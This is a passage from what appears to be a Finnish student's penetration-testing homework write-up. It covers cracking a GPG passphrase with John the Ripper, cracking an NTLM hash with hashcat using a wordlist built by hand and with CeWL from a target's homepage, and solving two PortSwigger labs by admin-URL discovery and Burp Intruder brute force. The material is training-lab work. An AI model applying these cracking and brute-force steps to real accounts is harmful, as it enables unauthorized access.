Cost 1 (s2k-count) is 65011712 for all loaded hashes
Cost 2 (hash algorithm [1:MD5 2:SHA1 3:RIPEMD160 8:SHA256 9:SHA384 10:SHA512 11:SHA224]) is 2 for all loaded hashes
Cost 3 (cipher algorithm [1:IDEA 2:3DES 3:CAST5 4:Blowfish 7:AES128 8:AES192 9:AES256 10:Twofish 11:Camellia128 12:Camellia192 13:Camellia256]) is 9 for all loaded hashes
Will run 2 OpenMP threads
Proceeding with single, rules:Single
Press 'q' or Ctrl-C to abort, almost any other key for status
Almost done: Processing the remaining buffered candidate passwords, if any.
Proceeding with wordlist:/usr/share/john/password.lst

secret           (?)     

1g 0:00:00:01 DONE 2/3 (2023-05-11 07:20) 0.7194g/s 11.51p/s 11.51c/s 11.51C/s mickey..secret
Use the "--show" option to display all of the cracked passwords reliably
Session completed.
```

--show komennolla pystyi myös tarkastelemaan tuloksia

```bash
┌──(kali㉿kali)-[~/john]
└─$ john hash --show                                                                                                                                        
?:secret

1 password hash cracked, 0 left
```
Salasanaksi paljastui `secret`

Kokeilin seuraavaksi avata tiedoston komennolla `gpg tiedosto.txt.gpg`, jonka jälkeen täytyi syöttää salasana, joka oli `secret`.

```bash
┌──(kali㉿kali)-[~/john]
└─$ gpg tiedosto.txt.gpg 
gpg: WARNING: no command supplied.  Trying to guess what you mean ...
gpg: AES256.CFB encrypted data
gpg: encrypted with 1 passphrase
```

Tämän jälkeen tiedosto.txt ilmestyi kansioon, joka oli luettavissa!

```bash
┌──(kali㉿kali)-[~/john]
└─$ ls
hash  tiedosto.txt  tiedosto.txt.gpg

┌──(kali㉿kali)-[~/john]
└─$ cat tiedosto.txt                                                                                                                                        
salaista tietoa
```

### d) Jurpon sivut. Ohhoh, sieppasit juuri Jurpon Windowsista NTLM-tiivisteen 83f1cf89225005caeb4e52c9ea9b00e0 . Liitteenä Jurpon kotisivulta leikattu ja liimattu teksti. Tee oma hyökkäyssanakirja ja murra tiiviste myöhempää liikkumista (lateral movement) varten.

```
Liite: Jurpon kotisivu

Jurpon kotisivu

MasterLazerMan on suosikkisankarini. Olen aika komea, koska harrastan thriatlonin lisäksi Foo Man Zhu -perinnepainia. Olen kotoisin Kouvolasta, jonka arkkitehtuuri saa sydämmeni sykkiimään vikkelämmin. 

Nähdään IRCissä, sähköpostissa tai DeepThinked-piilopalvelussa TORissa. 
```

Aloitin tekemällä yksinkertaisen sanalistan Jurpon kotisivun avainsanoista:

```bash
┌──(kali㉿kali)-[~/hashcat]
└─$ nano sanakirja

┌──(kali㉿kali)-[~/hashcat]
└─$ cat sanakirja
Jurpo
kotisivu
MasterLazerMan
suosikkisankari
komea
thriathlon
FooManZhu
Foo
Man
Zhu
Kouvola
IRC
email
TOR
DeepThinked
```

Sitten kokeilin murtaa tiivisteen `83f1cf89225005caeb4e52c9ea9b00e0` hashcatilla. Ensin 

```bash
┌──(kali㉿kali)-[~/hashcat]
└─$ hashcat -m 0 '83f1cf89225005caeb4e52c9ea9b00e0' sanakirja                                                                                               
hashcat (v6.2.6) starting
 ...
Session..........: hashcat                                
Status...........: Exhausted
Hash.Mode........: 0 (MD5)
Hash.Target......: 83f1cf89225005caeb4e52c9ea9b00e0
Time.Started.....: Thu May 11 10:17:57 2023 (0 secs)
Time.Estimated...: Thu May 11 10:17:57 2023 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (sanakirja)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:    51907 H/s (0.01ms) @ Accel:256 Loops:1 Thr:1 Vec:8
Recovered........: 0/1 (0.00%) Digests (total), 0/1 (0.00%) Digests (new)
Progress.........: 15/15 (100.00%)
Rejected.........: 0/15 (0.00%)
Restore.Point....: 15/15 (100.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: Jurpo -> DeepThinked
Hardware.Mon.#1..: Util: 50%

Started: Thu May 11 10:17:56 2023
Stopped: Thu May 11 10:17:59 2023
```
Ei tuloksia. Pitkään mietin olisiko sanalistaa pitänyt vielä hioa, mutta kun luin tehtävänannon uudestaan niin tajusin, että tiiviste kerrotaan olevan tyyppiä NTLM. Komennossani mode oli asetettu murtamaan MD5 tyyppisiä tiivisteitä.

Tarkistin hashid:llä oikean moden NTLM arvolle:
```
┌──(kali㉿kali)-[~/hashcat]
└─$ hashid -m '83f1cf89225005caeb4e52c9ea9b00e0'                                                                                                            
Analyzing '83f1cf89225005caeb4e52c9ea9b00e0'
[+] MD2 
[+] MD5 [Hashcat Mode: 0]
[+] MD4 [Hashcat Mode: 900]
[+] Double MD5 [Hashcat Mode: 2600]
[+] LM [Hashcat Mode: 3000]
[+] RIPEMD-128 
[+] Haval-128 
[+] Tiger-128 
[+] Skein-256(128) 
[+] Skein-512(128) 
[+] Lotus Notes/Domino 5 [Hashcat Mode: 8600]
[+] Skype [Hashcat Mode: 23]
[+] Snefru-128 
[+] NTLM [Hashcat Mode: 1000]   <---
[+] Domain Cached Credentials [Hashcat Mode: 1100]
[+] Domain Cached Credentials 2 [Hashcat Mode: 2100]
[+] DNSSEC(NSEC3) [Hashcat Mode: 8300]
[+] RAdmin v2.x [Hashcat Mode: 9900]
```
Murtaessa NTLM tyyppisiä salasanoja piti siis antaa komennoksi `hashcat -m 1000 '83f1cf89225005caeb4e52c9ea9b00e0' sanakirja`

```
┌──(kali㉿kali)-[~/hashcat]
└─$ hashcat -m 1000 '83f1cf89225005caeb4e52c9ea9b00e0' sanakirja                                                                                            
hashcat (v6.2.6) starting
... 

83f1cf89225005caeb4e52c9ea9b00e0:MasterLazerMan           
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 1000 (NTLM)
Hash.Target......: 83f1cf89225005caeb4e52c9ea9b00e0
Time.Started.....: Thu May 11 11:18:23 2023 (0 secs)
Time.Estimated...: Thu May 11 11:18:23 2023 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (sanakirja)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:    45167 H/s (0.01ms) @ Accel:256 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 15/15 (100.00%)
Rejected.........: 0/15 (0.00%)
Restore.Point....: 0/15 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: Jurpo -> DeepThinked
Hardware.Mon.#1..: Util: 50%

Started: Thu May 11 11:18:22 2023
Stopped: Thu May 11 11:18:25 2023
```
```
┌──(kali㉿kali)-[~/hashcat]
└─$ hashcat -m 1000 '83f1cf89225005caeb4e52c9ea9b00e0' sanakirja --show
83f1cf89225005caeb4e52c9ea9b00e0:MasterLazerMan
```
Tiiviste murrettu ja sen takaa selvisi sana `MasterLazerMan`

-----


Jutellessani kurssikaverin kanssa, antoi hän kätevän tavan luoda salasalistoja suoraan web-sivulla esiintyvistä sanoista [CeWL](https://manpages.org/cewl) työkalun avulla (Kiitos [Sicki](https://github.com/therealhalonen))

- CeWL on Kali Linuxissa valmiiksi asennettuna, mutta sen voi myös ladata ja asentaa komennolla: `sudo apt install cewl`

Kokeilin pystyttää python serverin ja imitoida Jurpon web-sivua. Tein index.html tiedoston, jonne lisäsin leikatun tekstin
```bash
┌──(kali㉿kali)-[~]
└─$ mkdir JurponKotisivu

┌──(kali㉿kali)-[~]
└─$ cd JurponKotisivu/

┌──(kali㉿kali)-[~/JurponKotisivu]
└─$ nano index.html

Jurpon kotisivu

MasterLazerMan on suosikkisankarini. Olen aika komea, koska harrastan thriatlonin lisäksi Foo Man Zhu -perinnepainia. 
Olen kotoisin Kouvolasta, jonka arkkitehtuuri saa sydämmeni sykkiimään vikkelämmin. 

Nähdään IRCissä, sähköpostissa tai DeepThinked-piilopalvelussa TORissa.
```
Sitten käynnistin python palvelimen ja menin sivulle localhost:8000

```bash
┌──(kali㉿kali)-[~/JurponKotisivu]
└─$ python3 -m http.server                                                                                                                                  
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
```

![2023-05-11_23-28](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/9e7c5555-64a1-4ad7-9bb6-8b271a3d0b80)

Vaikka sivu ei tulostanut ääkkösiä oikein, niin päätin kokeilla osaisiko työkalu silti lukea ne. Annoin komennon `cewl -w sanalista localhost:8000`, jossa `-w sanalista` on luotavan tiedoston nimi ja localhost:8000 on osoite, josta sanat luodaan
```bash
┌──(kali㉿kali)-[~/JurponKotisivu]
└─$ cewl -w sanalista localhost:8000
CeWL 5.5.2 (Grouping) Robin Wood (robin@digi.ninja) (https://digi.ninja/)

┌──(kali㉿kali)-[~/JurponKotisivu]
└─$ ls
index.html  sanalista

┌──(kali㉿kali)-[~/JurponKotisivu]
└─$ cat sanalista
Olen
Jurpon
kotisivu
MasterLazerMan
suosikkisankarini
aika
komea
koska
harrastan
thriatlonin
lisäksi
Foo                                                                                                                                                         
Man                                                                                                                                                         
Zhu                                                                                                                                                         
perinnepainia                                                                                                                                               
kotoisin                                                                                                                                                    
Kouvolasta
jonka
arkkitehtuuri
saa
sydämmeni
sykkiimään
vikkelämmin
Nähdään
IRCissä
sähköpostissa
tai
DeepThinked
piilopalvelussa
TORissa
```
Onnistui nopeasti ja kätevästi!

Sitten kokeilin murtaa uudelleen NTLM tiivisteen `'83f1cf89225005caeb4e52c9ea9b00e0'`. Sitä ennen poistin aiemmat tulokset, jotka varastoidaan potfileen komennolla `rm ~/.local/share/hashcat/hashcat.potfile`

```bash
┌──(kali㉿kali)-[~/JurponKotisivu]
└─$                                                                                                                                                         
rm ~/.local/share/hashcat/hashcat.potfile

┌──(kali㉿kali)-[~/JurponKotisivu]
└─$ hashcat -m 1000 '83f1cf89225005caeb4e52c9ea9b00e0' sanalista                                                                                            
hashcat (v6.2.6) starting
...
3f1cf89225005caeb4e52c9ea9b00e0:MasterLazerMan           
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 1000 (NTLM)
Hash.Target......: 83f1cf89225005caeb4e52c9ea9b00e0
Time.Started.....: Thu May 11 16:37:03 2023 (0 secs)
Time.Estimated...: Thu May 11 16:37:03 2023 (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (sanalista)
Guess.Queue......: 1/1 (100.00%)
Speed.#1.........:   114.9 kH/s (0.01ms) @ Accel:256 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 30/30 (100.00%)
Rejected.........: 0/30 (0.00%)
Restore.Point....: 0/30 (0.00%)
Restore.Sub.#1...: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#1....: Olen -> TORissa
Hardware.Mon.#1..: Util: 51%

Started: Thu May 11 16:37:03 2023
Stopped: Thu May 11 16:37:06 2023

┌──(kali㉿kali)-[~/JurponKotisivu]
└─$ hashcat -m 1000 '83f1cf89225005caeb4e52c9ea9b00e0' --show
83f1cf89225005caeb4e52c9ea9b00e0:MasterLazerMan
```
Onnistui, lisäksi tapa oli hauska ja helppo toteuttaa!



### e) Valitse 2: Ratkaise kaksi itse valitsemaasi tehtävää [PortSwigger labs](https://portswigger.net/web-security/all-labs) -sivulta. Tietysti sellaisia, jotka eivät ole olleet vielä läksynä.

**Tehtävä 1:**

**[Unprotected admin functionality with unpredictable URL](https://portswigger.net/web-security/access-control/lab-unprotected-admin-functionality-with-unpredictable-url)**

![2023-05-12_13-16](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/04236c1a-ce08-4281-8d93-f7beecee89c6)

Harjoituksen tarkoituksena oli siis löytää sivulta admin paneeli, joka sijaitsee osoitteessa, joka voi olla vaikeasti arvattavissa tai löydettävissä, vaikka käyttäisi työkaluja, kuten ffuf tai gobuster. Tämän jälkeen tehtävänä oli poistaa "carlos" niminen käyttäjä

Esimerkki vaikeasti löydettävästä sivusta:
```
https://insecure-website.com/administrator-panel-yb556
```
Ennen itse tehtävään menemistä, lukaisin läpi PortSwiggerin artikkelin aiheesta [Access control](https://portswigger.net/web-security/access-control), jossa on esimerkki JavaScript koodinpätkästä, jonka tarkoituksena on rakentaa käyttäjälle sivu käyttäjän roolin perusteella.  
```
<script>
var isAdmin = false;
if (isAdmin) {
	...
	var adminPanelTag = document.createElement('a');
	adminPanelTag.setAttribute('https://insecure-website.com/administrator-panel-yb556');
	adminPanelTag.innerText = 'Admin panel';
	...
}
</script>
```
Eli, jos käyttäjä on rooliltaan admin -käyttäjä, niin käyttäjän käyttöliittymään lisätää linkki administrator paneeliin. Linkki on kuitenkin avoin ja näkyvillä sivun lähdekoodista.

Aloitin labran ja suoraan lukemani perusteella avasin Firefoxin kehittäjätyökalut (F12). Kokeilin etsiä lähdekoodista sanaa "script", jolla sain kolme tulosta. Viimeinen tuloksista osui oikeaan ja sain selville admin paneelin sivun, joka tässä tapauksessa oli `/admin-6x9b3l`!

![2023-05-12_13-46](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/7756e951-7a9b-40cb-94ad-54d4cfb4ae71)


Sitten menin kyseiseeen osoitteeseen ja poistin käyttäjän carlos, jolloin harjoitus ratkesi!

![2023-05-12_14-04](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/47906cd9-742b-4d5f-85b6-d2749a4dd085)

![2023-05-12_14-06](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/e46988a1-8526-4a62-bbea-41e5e5fbe64d)

-----

**Tehtävä 2:**

[Username enumeration via subtly different responses](https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-subtly-different-responses)

![2023-05-12_15-16](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/3d441347-7e21-4c37-8332-2d3fc903c4e2)

Harjoituksessa oli tarkoitus ensin selvittää haavoittuvien HTTP vastauksen perusteella, että onko käyttäjä olemassa ja sitten brute force hyökkäyksen avulla murtaa käyttäjän salasana. 

Aloitin kaappaamalla menevän ja tulevan liikenteen BurpSuitella. Sitten syötin kirjautumistietoihin jotain, tässä tapauksessa `admin : admin`.

![2023-05-12_15-27](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/67e57aa3-962d-41b8-b938-14aad1fcef7c)

Vastaukseksi sain `Invalid username or password.`

![2023-05-12_16-00](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/63b25cee-e546-4b81-a04f-9ea55c105372)

Seuraava vaihe oli lähettää pyyntöjä eri käyttäjänimillä ja katsoa tuleeko minkäänlaisia muita vastauksia. Kokeilin lähettää lomakkeen BurpSuiten Intruderille, jossa määritin sille payload listan nimistä, joita se kokeilee.

Payloadiksi asetin tehtävän alussa saadut käyttäjänimet

![2023-05-12_16-15](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/7dec17a8-d71d-445c-8bdc-a811a334e4e3)

Asetin vielä "suodattimen", joka näyttää tuloksien vieressä Stringin `Invalid username or password.`, jos sellainen esiintyy. Näin pystyisin poimimaan sen, jossa tulostetta ei ole tai se on eri muodossa

![2023-05-12_16-17](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/f949661f-42c3-4d49-a23a-6378b782f445)

Tämän jälkeen aloitin hyökkäyksen. Kun hyökkäys oli valmis ja sain tulokset, niin yksi erottui muiden joukosta. Käyttäjä `ao` saa vastauksessaan yhden merkin vähemmän (piste puuttuu lopusta), kuin muut. Oletin, että olin oikeilla jäljillä.

![2023-05-12_16-19](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/560594cf-4ca3-4a33-afd2-3979f3cd8d7f)

Seuraavaksi vaihdoin käyttäjäksi `ao`, ja lähetin salasanakentän taas Intruderille. 

![2023-05-12_16-46](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/affb8ef8-e12e-40d9-b953-6b68fe409ae0)

Lisäsin payloadiksi tehtävän alussa saadut salasanat ja sitten käynnistin hyökkäyksen

![2023-05-12_16-48](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/efe9bb66-eb59-4e6e-8f35-23558eba9855)

Kun hyökkäys oli valmis, niin pyyntöjen Statuksesta näki taas, että joukosta erottui yksi. Muut saivat Status arvoksi 200, kun taas `computer` sai arvoksi 302

![kuva](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/6b23af6f-879c-474b-b724-d9d5ddfb7598)

Salasana `computer` sopii käyttäjälle `ao`, ja kun testasin kirjautua tiedoilla sivulle:

![2023-05-12_16-11](https://github.com/miljonka/Tunkeutumistestaus/assets/112076418/a5a961b4-33b0-4622-88f9-c2267e0b16f9)


Tehtävässä käytetyt salasanalistat:

https://portswigger.net/web-security/authentication/auth-lab-usernames

https://portswigger.net/web-security/authentication/auth-lab-passwords
